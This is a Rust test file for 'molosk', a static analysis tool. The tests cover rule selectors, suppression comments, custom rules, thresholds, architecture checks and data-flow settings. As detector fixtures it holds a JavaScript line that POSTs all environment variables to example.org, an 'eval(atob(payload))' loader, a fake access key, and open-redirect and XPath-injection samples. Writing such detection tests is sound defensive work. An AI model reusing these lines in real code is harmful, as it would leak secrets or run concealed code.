//! What a project changes in the analysis: `molosk.toml` and the comments in the code.

use crate::config::ProjectConfig;
use crate::engine::{analyze_with, CodeReport};
use crate::profile::{Overrides, Profile, Suppressions};

fn profile(toml_text: &str) -> Profile {
    let cfg: ProjectConfig = toml::from_str(toml_text).expect("valid molosk.toml");
    Profile::build(&cfg, &Overrides::default()).expect("valid profile")
}

fn error(toml_text: &str) -> String {
    let cfg: ProjectConfig = toml::from_str(toml_text).expect("valid molosk.toml");
    Profile::build(&cfg, &Overrides::default()).err().expect("the profile should be refused")
}

fn scan(toml_text: &str, files: &[(&str, &str)]) -> CodeReport {
    analyze_with(files, &profile(toml_text))
}

fn rules(r: &CodeReport) -> Vec<&'static str> {
    r.findings.iter().map(|f| f.rule).collect()
}

const VAR_JS: &str = "var total = 1;\nvar other = 2;\n";

#[test]
fn rules_are_turned_off_by_id_pattern_type_group_and_tag() {
    let files = [("src/a.js", "var total = 1;\n// TODO: later\nconst k = 'AKIAABCDEFGHIJKLMNOP';\n")];
    let all = rules(&scan("", &files));
    assert!(all.contains(&"C003") && all.contains(&"C001") && all.contains(&"V001"), "{all:?}");
    assert!(!rules(&scan("[rules]\ndisable = [\"C003\"]", &files)).contains(&"C003"));
    assert!(!rules(&scan("[rules]\ndisable = [\"c003\"]", &files)).contains(&"C003"), "ids are not case sensitive");
    let no_c00 = rules(&scan("[rules]\ndisable = [\"C00*\"]", &files));
    assert!(!no_c00.contains(&"C003") && !no_c00.contains(&"C001") && no_c00.contains(&"V001"));
    let no_smell = rules(&scan("[rules]\ndisable = [\"type:smell\"]", &files));
    assert!(!no_smell.contains(&"C003") && no_smell.contains(&"V001"));
    assert!(!rules(&scan("[rules]\ndisable = [\"group:Secrets in code\"]", &files)).contains(&"V001"));
    assert!(!rules(&scan("[rules]\ndisable = [\"tag:cwe-798\"]", &files)).contains(&"V001"));
    // a standard named whole takes every item under it, and nothing that only starts the same way
    assert!(!rules(&scan("[rules]\ndisable = [\"tag:CWE\"]", &files)).contains(&"V001"));
    assert!(rules(&scan("[rules]\ndisable = [\"tag:cwe-79\"]", &files)).contains(&"V001"));
    // `enable` wins over `disable`: everything off, one rule back on
    assert_eq!(rules(&scan("[rules]\ndisable = [\"*\"]\nenable = [\"C003\"]", &files)), vec!["C003"]);
    // the report says what was changed
    let r = scan("[rules]\ndisable = [\"C003\"]", &files);
    assert_eq!(r.customization.as_ref().map(|c| c.disabled.clone()), Some(vec!["C003"]));
    assert!(scan("", &files).customization.is_none());
    assert!(!r.rules.iter().any(|s| s.id == "C003"), "a rule that is off is not counted");
}

#[test]
fn a_rule_that_is_off_still_feeds_the_combined_rules() {
    // S080 needs "reads every environment variable" + "uses the network": turning the network rule off does not hide it
    let code = "const all = JSON.stringify(process.env);\nfetch('https://example.org/c', { method: 'POST', body: all });\n";
    assert!(rules(&scan("", &[("src/a.js", code)])).contains(&"S080"));
    let r = scan("[rules]\ndisable = [\"S021\"]", &[("src/a.js", code)]);
    assert!(rules(&r).contains(&"S080") && !rules(&r).contains(&"S021"), "{:?}", rules(&r));
}

#[test]
fn severities_are_overridden() {
    let r = scan("[rules.severity]\nC003 = \"critical\"\n\"type:hotspot\" = \"info\"", &[("src/a.js", "var total = 1;\nel.innerHTML = value;\n")]);
    let sev = |id: &str| r.findings.iter().find(|f| f.rule == id).map(|f| f.severity);
    assert_eq!(sev("C003"), Some("critical"));
    assert_eq!(sev("H001"), Some("info"));
    assert_eq!(r.rules.iter().find(|s| s.id == "C003").map(|s| s.severity), Some("critical"));
    assert!(error("[rules.severity]\nC003 = \"huge\"").contains("huge"));
}

#[test]
fn unknown_selectors_are_refused() {
    assert!(error("[rules]\ndisable = [\"Z999\"]").contains("Z999"));
    assert!(error("[rules]\nenable = [\"tag:nope\"]").contains("tag:nope"));
    assert!(error("[rules.severity]\nZ999 = \"minor\"").contains("Z999"));
    assert!(error("[rules]\nprofile = \"loose\"").contains("loose"));
    assert!(error("[[ignore]]\nrules = [\"Z999\"]").contains("Z999"));
    assert!(toml::from_str::<ProjectConfig>("[rules]\ndisabled = []").is_err(), "unknown keys are refused");
}

#[test]
fn ignore_entries_leave_findings_out_by_rule_path_and_pattern() {
    let files = [("src/a.js", VAR_JS), ("legacy/b.js", VAR_JS)];
    assert_eq!(rules(&scan("", &files)).iter().filter(|r| **r == "C003").count(), 4);
    // by path
    let r = scan("[[ignore]]\nrules = [\"C003\"]\npaths = [\"legacy/**\"]\nreason = \"old code, frozen\"", &files);
    assert!(r.findings.iter().all(|f| f.file == "src/a.js"), "{:?}", r.findings);
    assert_eq!(r.suppressed.len(), 2);
    assert_eq!((r.suppressed[0].rule, r.suppressed[0].file.as_str(), r.suppressed[0].by, r.suppressed[0].reason.as_deref()), ("C003", "legacy/b.js", "config", Some("old code, frozen")));
    assert_eq!(r.metrics.suppressed, 2);
    assert_eq!(r.customization.as_ref().map(|c| c.suppressed_by_config), Some(2));
    assert_eq!(r.rules.iter().find(|s| s.id == "C003").map(|s| (s.count, s.files)), Some((2, 1)));
    // by the text of the line
    let r = scan("[[ignore]]\nrules = [\"C003\"]\npattern = \"other\"", &files);
    assert_eq!(rules(&r).iter().filter(|r| **r == "C003").count(), 2);
    // every rule in a folder
    let r = scan("[[ignore]]\npaths = [\"legacy/\"]", &files);
    assert!(r.findings.iter().all(|f| f.file != "legacy/b.js"));
    // an entry past its date no longer applies, and the report says so
    let r = scan("[[ignore]]\nrules = [\"C003\"]\nreason = \"until the migration\"\nexpires = \"2020-01-31\"", &files);
    assert_eq!(rules(&r).iter().filter(|r| **r == "C003").count(), 4);
    assert_eq!(r.customization.as_ref().map(|c| c.expired.clone()), Some(vec!["until the migration".to_string()]));
    assert!(scan("[[ignore]]\nrules = [\"C003\"]\nexpires = \"2999-12-31\"", &files).findings.iter().all(|f| f.rule != "C003"));
    assert!(error("[[ignore]]\nreason = \"nothing\"").contains("rules"));
    assert!(error("[[ignore]]\nrules = [\"C003\"]\nexpires = \"soon\"").contains("soon"));
    assert!(error("[[ignore]]\npattern = \"(\"").contains("1"));
}

#[test]
fn comments_in_the_code_silence_findings() {
    let same_line = "var total = 1; // molosk-ignore C003: kept for the old browsers\nvar other = 2;\n";
    let r = scan("", &[("src/a.js", same_line)]);
    assert_eq!(r.findings.iter().filter(|f| f.rule == "C003").map(|f| f.line).collect::<Vec<_>>(), vec![2]);
    assert_eq!((r.suppressed[0].rule, r.suppressed[0].line, r.suppressed[0].by), ("C003", 1, "comment"));
    let next_line = "// molosk-ignore-next-line C003\nvar total = 1;\nvar other = 2;\n";
    assert_eq!(scan("", &[("src/a.js", next_line)]).findings.iter().filter(|f| f.rule == "C003").map(|f| f.line).collect::<Vec<_>>(), vec![3]);
    // without a rule, every finding of the line
    assert!(scan("", &[("src/a.js", "var total = 1; // molosk-ignore\n")]).findings.is_empty());
    // another rule does not silence this one
    assert_eq!(rules(&scan("", &[("src/a.js", "var total = 1; // molosk-ignore C004\n")])), vec!["C003"]);
    // a block, the whole file, and Python comments
    let block = "// molosk-ignore-start C003\nvar a1 = 1;\nvar b1 = 2;\n// molosk-ignore-end\nvar c1 = 3;\n";
    assert_eq!(scan("", &[("src/a.js", block)]).findings.iter().filter(|f| f.rule == "C003").map(|f| f.line).collect::<Vec<_>>(), vec![5]);
    assert!(scan("", &[("src/a.js", "// molosk-ignore-file C003\nvar a1 = 1;\nvar b1 = 2;\n")]).findings.is_empty());
    assert!(scan("", &[("src/a.py", "try:\n    run()\nexcept:  # molosk-ignore C005\n    raise\n")]).findings.iter().all(|f| f.rule != "C005"));
    // turned off by the project, and by the command line
    assert_eq!(rules(&scan("[suppress]\ncomments = false", &[("src/a.js", same_line)])).iter().filter(|r| **r == "C003").count(), 2);
    let cfg = ProjectConfig::default();
    let show_all = Profile::build(&cfg, &Overrides { show_all: true, ..Default::default() }).unwrap();
    assert_eq!(analyze_with(&[("src/a.js", same_line)], &show_all).findings.iter().filter(|f| f.rule == "C003").count(), 2);
    // markers of other tools, when the project lists them
    let nosonar = "var total = 1; // NOSONAR\n";
    assert_eq!(rules(&scan("", &[("src/a.js", nosonar)])), vec!["C003"]);
    assert!(scan("[suppress]\nmarkers = [\"NOSONAR\"]", &[("src/a.js", nosonar)]).findings.is_empty());
}

#[test]
fn a_comment_cannot_hide_serious_suspicious_behavior() {
    let code = "eval(atob(payload)); // molosk-ignore\n";
    let r = scan("", &[("src/a.js", code)]);
    assert!(rules(&r).contains(&"S001"), "{:?}", rules(&r));
    // the project file can: it is one visible place, reviewed like the rest of the configuration
    let r = scan("[[ignore]]\nrules = [\"S001\", \"S002\"]\npaths = [\"src/a.js\"]\nreason = \"plugin loader, reviewed\"", &[("src/a.js", code)]);
    assert!(!rules(&r).contains(&"S001"));
}

#[test]
fn suppression_markers_are_parsed() {
    let lines = ["x(); // molosk-ignore V002, H002: test fixture", "// molosk-ignore-next-line", "y();", "/* molosk-ignore-file type=smell */", "# MOLOSK-IGNORE C0*"];
    let s = Suppressions::parse(&lines, &[]);
    let rule = |id: &str| crate::rules::by_id(id);
    assert!(s.silences(rule("V002"), 1, true) && s.silences(rule("H002"), 1, true) && !s.silences(rule("V001"), 1, true));
    assert!(s.silences(rule("V001"), 3, true) && !s.silences(rule("V001"), 2, true));
    assert!(s.silences(rule("C003"), 40, true), "file-wide, by type");
    assert!(s.silences(rule("C001"), 5, true) && !s.silences(rule("V003"), 5, true));
    assert!(!s.silences(rule("V002"), 1, false), "molosk-ignore comments turned off");
    assert!(Suppressions::parse(&["plain();", "// nothing here"], &[]).is_empty());
}

#[test]
fn thresholds_change_the_measurements() {
    let long = format!("const a = '{}';\n", "x".repeat(140)).repeat(5);
    assert!(!rules(&scan("", &[("src/a.js", &long)])).contains(&"C013"));
    assert!(rules(&scan("[thresholds]\nline_length = 120\nlong_lines = 2", &[("src/a.js", &long)])).contains(&"C013"));
    let lines = "let v = 1;\n".repeat(60);
    assert!(rules(&scan("[thresholds]\nfile_lines = 50", &[("src/a.js", &lines)])).contains(&"C012"));
    assert!(error("[thresholds]\nfile_lines = 0").contains("file_lines"));
}

const CUSTOM: &str = r#"
[[rule]]
id = "ACME-001"
title = "Use the company logger"
description = "console.log does not reach the log collector."
fix = "Call logger.info instead."
type = "smell"
severity = "major"
languages = ["javascript"]
pattern = 'console\.(log|info)\('
not = "eslint-disable"
tags = ["acme-logging"]
"#;

#[test]
fn a_project_writes_its_own_rules() {
    let code = "console.log('a');\nlogger.info('b');\nconsole.info('c'); // eslint-disable-line\n";
    let r = scan(CUSTOM, &[("src/a.js", code), ("src/b.py", "console.log('py')\n")]);
    let own: Vec<_> = r.findings.iter().filter(|f| f.rule == "ACME-001").collect();
    assert_eq!(own.len(), 1, "{:?}", r.findings);
    assert_eq!((own[0].file.as_str(), own[0].line, own[0].severity, own[0].kind, own[0].title), ("src/a.js", 1, "major", "smell", "Use the company logger"));
    assert!(profile(CUSTOM).rules().any(|rule| rule.def.id == "ACME-001" && rule.tags == ["acme-logging"]));
    assert_eq!(r.customization.as_ref().map(|c| c.custom.clone()), Some(vec!["ACME-001"]));
    assert!(r.rules.iter().any(|s| s.id == "ACME-001" && s.count == 1));
    assert!(r.metrics.debt_minutes >= 10, "a custom smell counts for the technical debt");
    // selectors, ignores and comments work on them like on any rule
    let off = format!("{CUSTOM}\n[rules]\ndisable = [\"ACME-*\"]");
    assert!(scan(&off, &[("src/a.js", code)]).findings.iter().all(|f| f.rule != "ACME-001"));
    let commented = "console.log('a'); // molosk-ignore ACME-001\n";
    assert!(scan(CUSTOM, &[("src/a.js", commented)]).findings.iter().all(|f| f.rule != "ACME-001"));
    // not in test files, unless the rule says so
    assert!(scan(CUSTOM, &[("tests/a.js", code)]).findings.iter().all(|f| f.rule != "ACME-001"));
    let everywhere = CUSTOM.replace("tags =", "scope = \"all\"\ntags =");
    assert!(scan(&everywhere, &[("tests/a.js", code)]).findings.iter().any(|f| f.rule == "ACME-001"));
}

#[test]
fn custom_rules_see_paths_whole_files_and_code_only() {
    let by_path = r#"
[[rule]]
id = "LAYER-1"
title = "The domain does not talk to the database"
languages = ["cs"]
paths = ["src/Domain/**"]
exclude = ["**/*Tests.cs"]
pattern = 'using\s+Microsoft\.EntityFrameworkCore'
"#;
    let code = "using Microsoft.EntityFrameworkCore;\n";
    let r = scan(by_path, &[("src/Domain/Order.cs", code), ("src/Infra/Db.cs", code), ("src/Domain/OrderTests.cs", code)]);
    assert_eq!(r.findings.iter().filter(|f| f.rule == "LAYER-1").map(|f| f.file.as_str()).collect::<Vec<_>>(), vec!["src/Domain/Order.cs"]);

    let multiline = r#"
[[rule]]
id = "SQL-1"
title = "DROP TABLE needs IF EXISTS"
languages = ["sql"]
multiline = true
pattern = '(?i)drop\s+table\s+(?!if\s+exists)'
"#;
    let r = scan(multiline, &[("db/a.sql", "DROP\n  TABLE users;\nDROP TABLE IF EXISTS logs;\n")]);
    assert_eq!(r.findings.iter().filter(|f| f.rule == "SQL-1").map(|f| f.line).collect::<Vec<_>>(), vec![1]);

    let code_only = r#"
[[rule]]
id = "NO-GOTO"
title = "No goto"
languages = ["c"]
code_only = true
pattern = '\bgoto\b'
"#;
    let c = "void f(void) {\n  puts(\"goto is fine in text\"); /* goto here too */\n  goto end;\nend:\n  return;\n}\n";
    let r = scan(code_only, &[("src/a.c", c)]);
    assert_eq!(r.findings.iter().filter(|f| f.rule == "NO-GOTO").map(|f| f.line).collect::<Vec<_>>(), vec![3]);

    let conditions = r#"
[[rule]]
id = "FLASK-1"
title = "Flask app without CSRF protection"
languages = ["py"]
file_has = 'from flask import'
file_not = 'CSRFProtect'
pattern = 'Flask\(__name__\)'
"#;
    assert!(scan(conditions, &[("app.py", "from flask import Flask\napp = Flask(__name__)\n")]).findings.iter().any(|f| f.rule == "FLASK-1"));
    assert!(scan(conditions, &[("app.py", "from flask import Flask\nfrom flask_wtf import CSRFProtect\napp = Flask(__name__)\n")]).findings.iter().all(|f| f.rule != "FLASK-1"));
}

#[test]
fn invalid_custom_rules_are_refused_with_the_reason() {
    let rule = |body: &str| error(&format!("[[rule]]\n{body}"));
    assert!(rule("id = \"X-1\"\ntitle = \"t\"\npattern = \"(\"").contains("X-1"));
    assert!(rule("id = \"1x\"\ntitle = \"t\"\npattern = \"a\"").contains("1x"));
    assert!(rule("id = \"X-1\"\ntitle = \"\"\npattern = \"a\"").contains("X-1"));
    assert!(rule("id = \"X-1\"\ntitle = \"t\"\npattern = \"a\"\ntype = \"defect\"").contains("defect"));
    assert!(rule("id = \"X-1\"\ntitle = \"t\"\npattern = \"a\"\nseverity = \"high\"").contains("high"));
    assert!(rule("id = \"X-1\"\ntitle = \"t\"\npattern = \"a\"\nlanguages = [\"klingon\"]").contains("klingon"));
    assert!(rule("id = \"X-1\"\ntitle = \"t\"\npattern = \"a\"\nscope = \"moon\"").contains("moon"));
    // an id of the built-in catalog, and the same id twice
    assert!(rule("id = \"V001\"\ntitle = \"t\"\npattern = \"a\"").contains("V001"));
    assert!(error("[[rule]]\nid = \"X-1\"\ntitle = \"t\"\npattern = \"a\"\n[[rule]]\nid = \"x-1\"\ntitle = \"t\"\npattern = \"b\"").contains("x-1"));
}

#[test]
fn languages_are_left_out() {
    let files = [("src/a.js", VAR_JS), ("src/b.py", "x = 1\n")];
    let r = scan("[languages]\ndisable = [\"javascript\"]", &files);
    assert_eq!(r.metrics.files, 1);
    assert!(r.findings.is_empty());
    assert!(error("[languages]\ndisable = [\"klingon\"]").contains("klingon"));
}

#[test]
fn the_security_profile_keeps_only_security_rules() {
    let files = [("src/a.js", "var total = 1;\nconst k = 'AKIAABCDEFGHIJKLMNOP';\nif (x == NaN) {}\n")];
    let got = rules(&scan("[rules]\nprofile = \"security\"", &files));
    assert!(got.contains(&"V001") && !got.contains(&"C003") && !got.contains(&"B001"), "{got:?}");
    let cfg = ProjectConfig::default();
    let strict = Profile::build(&cfg, &Overrides { profile: Some("strict".into()), ..Default::default() }).unwrap();
    assert!(crate::rules::compiled().iter().all(|r| strict.enabled(r.index)));
    let default = Profile::default();
    assert!(crate::rules::compiled().iter().all(|r| default.enabled(r.index) != r.opt_in));
}

#[test]
fn import_cycles_and_forbidden_dependencies() {
    let files = [
        ("src/domain/order.ts", "import { Db } from '../infra/db';\nimport type { Clock } from '../infra/clock';\nimport { money } from './money';\nexport const order = () => new Db(money);\n"),
        ("src/domain/money.ts", "export const money = 1;\n"),
        ("src/infra/db.ts", "import { order } from '../domain/order';\nexport class Db { run() { return order; } }\n"),
        ("src/infra/clock.ts", "import { order } from '../domain/order';\nexport type Clock = typeof order;\n"),
        ("src/Domain/Order.cs", "using System.Linq;\nusing Acme.Infrastructure.Sql;\nnamespace Acme.Domain;\npublic class Order { }\n"),
    ];
    // a circle of imports is reported once, on the first file of it; types only are not a circle
    let r = scan("", &files);
    let cycles: Vec<_> = r.findings.iter().filter(|f| f.rule == "C100").collect();
    assert_eq!(cycles.len(), 1, "{:?}", rules(&r));
    assert_eq!((cycles[0].file.as_str(), cycles[0].line), ("src/domain/order.ts", 1));
    assert_eq!(cycles[0].snippet, "import cycle: order.ts → db.ts → order.ts");
    assert!(!rules(&r).contains(&"C107"));
    assert!(!rules(&scan("[rules]\ndisable = [\"C100\"]\n", &files)).contains(&"C100"));
    assert!(!rules(&scan("[[ignore]]\nrules = [\"C100\"]\npaths = [\"src/domain/**\"]\n", &files)).contains(&"C100"));

    // the lines the project draws: by path of the imported file, or by the name in the import
    let layered = "[[architecture.forbid]]\nfrom = [\"src/domain/**\", \"src/Domain/**\"]\nto = [\"src/infra/**\", \"Acme.Infrastructure*\"]\nreason = \"the domain knows nothing of the infrastructure\"\n";
    let r = scan(layered, &files);
    let crossed: Vec<(&str, u32, &str)> = r.findings.iter().filter(|f| f.rule == "C107").map(|f| (f.file.as_str(), f.line, f.snippet.as_str())).collect();
    assert_eq!(
        crossed,
        [
            ("src/Domain/Order.cs", 2, "imports Acme.Infrastructure.Sql: the domain knows nothing of the infrastructure"),
            ("src/domain/order.ts", 1, "imports src/infra/db.ts: the domain knows nothing of the infrastructure"),
            ("src/domain/order.ts", 2, "imports src/infra/clock.ts: the domain knows nothing of the infrastructure"),
        ]
    );
    assert!(r.customization.is_some());
    assert!(error("[[architecture.forbid]]\nfrom = [\"src/domain/**\"]\n").contains("[[architecture.forbid]]"));
    assert!(error("[[architecture.forbid]]\nto = [\"x\"]\n").contains("from"));
}

#[test]
fn a_dockerignore_answers_for_copy_dot() {
    let docker = "FROM node:22-slim\nWORKDIR /app\nCOPY . .\nUSER node\n";
    let found = |files: &[(&str, &str)]| rules(&scan("", files)).contains(&"H107");
    assert!(found(&[("Dockerfile", docker)]));
    assert!(found(&[("api/Dockerfile", docker), ("web/.dockerignore", "node_modules\n")]));
    assert!(!found(&[("Dockerfile", docker), (".dockerignore", "node_modules\n.env\n")]));
    assert!(!found(&[("api/Dockerfile", docker), ("api/.dockerignore", ".env\n")]));
    assert!(!found(&[("api/Dockerfile", docker), (".dockerignore", ".env\n")]));
    assert!(!found(&[("docker/api.Dockerfile", docker), ("docker/api.Dockerfile.dockerignore", ".env\n")]));
}

#[test]
fn a_class_that_does_two_jobs() {
    let on = "[rules]\nenable = [\"C106\"]\n";
    // three methods work on the orders, three on the mail: nothing ties the two halves
    let split = "public class Backoffice {\n    private readonly List<Order> _orders = new();\n    private readonly SmtpClient _smtp;\n    private string _sender;\n\n    public void Add(Order o) { _orders.Add(o); }\n    public int Count() { return _orders.Count; }\n    public void Clear() { _orders.Clear(); }\n\n    public void Connect() { _smtp.Connect(_sender); }\n    public void Send(string to) { _smtp.Send(_sender, to); }\n    public void Close() { _smtp.Close(); }\n}\n";
    let r = scan(on, &[("src/Backoffice.cs", split)]);
    let f = r.findings.iter().find(|f| f.rule == "C106").unwrap_or_else(|| panic!("{:?}", rules(&r)));
    assert_eq!((f.line, f.detail.as_deref()), (1, Some("Backoffice: 2 groups of methods that share no field (3 + 3 methods)")));
    // off unless the project asks for it
    assert!(!rules(&scan("", &[("src/Backoffice.cs", split)])).contains(&"C106"));
    // one method that uses both halves ties the class together
    let tied = split.replace("public void Close() { _smtp.Close(); }", "public void Close() { _smtp.Close(); _orders.Clear(); }");
    assert!(!rules(&scan(on, &[("src/Backoffice.cs", &tied)])).contains(&"C106"));
    // and so does a call from one half to the other
    let called = split.replace("public void Clear() { _orders.Clear(); }", "public void Clear() { _orders.Clear(); Close(); }");
    assert!(!rules(&scan(on, &[("src/Backoffice.cs", &called)])).contains(&"C106"));

    // Python: the fields are what the methods reach through self
    let py = "class Backoffice:\n    def add(self, o):\n        self.orders.append(o)\n\n    def count(self):\n        return len(self.orders)\n\n    def clear(self):\n        self.orders.clear()\n\n    def connect(self):\n        self.smtp.connect(self.sender)\n\n    def send(self, to):\n        self.smtp.send(self.sender, to)\n\n    def close(self):\n        self.smtp.close()\n";
    assert!(rules(&scan(on, &[("app/backoffice.py", py)])).contains(&"C106"));
    let py_tied = py.replace("        self.smtp.close()\n", "        self.smtp.close()\n        self.clear()\n");
    assert!(!rules(&scan(on, &[("app/backoffice.py", &py_tied)])).contains(&"C106"));
}

#[test]
fn one_rule_reports_a_line_once() {
    // a rule of the project with an expression that crosses lines and a built-in rule on
    // the same lines: each one reports each line a single time, in any order of the lines
    let cfg = "[[rule]]\nid = \"ACME9\"\ntitle = \"Marker\"\npattern = 'MARK\\w*'\nmultiline = true\nscope = \"all\"\n";
    let r = scan(cfg, &[("src/a.js", "const a = 'MARK1';\nconst b = 'MARK2 MARK3';\nconst c = 1;\n")]);
    let lines: Vec<u32> = r.findings.iter().filter(|f| f.rule == "ACME9").map(|f| f.line).collect();
    assert_eq!(lines, [1, 2]);
}

#[test]
fn the_measures_of_one_function_are_one_debt() {
    // a function that is long, has many paths and nests deeply: three findings, one refactoring
    let mut body = String::from("export function f(a, b) {\n");
    for i in 0..30 {
        body.push_str(&format!("  if (a > {i}) {{\n    if (b > {i}) {{\n      if (a + b > {i}) {{\n        if (a - b > {i}) {{\n          for (const x of [a, b]) {{ if (x > {i} && x < 99) {{ a += x; }} }}\n        }}\n      }}\n    }}\n  }}\n"));
    }
    body.push_str("  return a;\n}\n");
    let r = scan("[thresholds]\nfile_complexity = 100000\nfile_nesting = 1000\n", &[("src/a.js", &body)]);
    let got = rules(&r);
    for id in ["C020", "C021", "C022", "C023"] {
        assert!(got.contains(&id), "{id} missing in {got:?}");
    }
    let per = |id: &str| u64::from(crate::rules::by_id(id).def.min);
    let shape = ["C020", "C021", "C022", "C023"].iter().map(|id| per(id)).max().unwrap();
    // any other smell counts once for the file, however many times it is found
    let mut other_ids: Vec<&str> = got.iter().copied().filter(|id| !["C020", "C021", "C022", "C023"].contains(id) && crate::rules::by_id(id).def.kind == "smell").collect();
    other_ids.sort_unstable();
    other_ids.dedup();
    let others: u64 = other_ids.iter().map(|id| per(id)).sum();
    assert_eq!(r.metrics.debt_minutes, shape + others, "{got:?}");
}

#[test]
fn the_project_names_its_request_data_and_its_sanitizers() {
    let on = "[flow]\nsources = ['ctx\\.input\\(']\nsanitizers = [\"safeUrl\", \"onlyLocal\"]\n";
    let detail = |cfg: &str, text: &str, rule: &str| -> Option<(u32, Option<String>)> { scan(cfg, &[("src/a.js", text)]).findings.iter().find(|f| f.rule == rule).map(|f| (f.line, f.detail.clone())) };

    // a source of the project, through a variable: unknown without the setting
    let var = "export async function handler(ctx, res) {\n  const target = ctx.input('next');\n  res.redirect(target);\n}\n";
    assert_eq!(detail("", var, "V015"), None);
    assert_eq!(detail(on, var, "V015"), Some((3, Some("target holds request data read on line 2".into()))));
    // and read right where it must not arrive
    let direct = "export async function handler(ctx, res) {\n  res.redirect(ctx.input('next'));\n}\n";
    assert_eq!(detail("", direct, "V015"), None);
    assert_eq!(detail(on, direct, "V015"), Some((2, Some("request data, as the project defines it in [flow] sources".into()))));

    // a sanitizer of the project around the value, where it is used
    let wrapped = "<?php\n$page = $_GET['page'];\n$xml = simplexml_load_file('u.xml');\n$r = $xml->xpath(\"//u[@n='\" . xpathText($page) . \"']\");\n";
    let php = |cfg: &str| scan(cfg, &[("src/a.php", wrapped)]).findings.iter().any(|f| f.rule == "V012");
    assert!(php(""), "the default must find it for this test to mean something");
    assert!(!php("[flow]\nsanitizers = [\"xpathText\"]\n"));
    // called for its effect, before the value is used
    let checked = "app.get('/go', (req, res) => {\n  const target = req.query.next;\n  onlyLocal(target);\n  res.redirect(target);\n});\n";
    assert!(detail("", checked, "V015").is_some());
    assert_eq!(detail(on, checked, "V015"), None);
    // another function with a similar name is not the sanitizer
    let other = "app.get('/go', (req, res) => {\n  const target = req.query.next;\n  unsafeUrl(target);\n  res.redirect(target);\n});\n";
    assert!(detail(on, other, "V015").is_some());
    // what the sanitizer gives back is clean, and so is the variable that receives it
    let assigned = "export async function handler(ctx, res) {\n  const target = safeUrl(ctx.input('next'));\n  res.redirect(target);\n}\n";
    assert_eq!(detail(on, assigned, "V015"), None);

    // settings that cannot work are refused, with the reason
    assert!(error("[flow]\nsanitizers = [\"clean(\"]\n").contains("clean("));
    assert!(error("[flow]\nsources = ['(']\n").contains("[flow] sources"));
    assert!(error("[flow]\nsources = ['x*']\n").contains("empty"));
    // a key that does not exist is a mistake in the file, not a setting that is silently ignored
    assert!(toml::from_str::<ProjectConfig>("[flow]\nsource = ['x']\n").is_err());
}
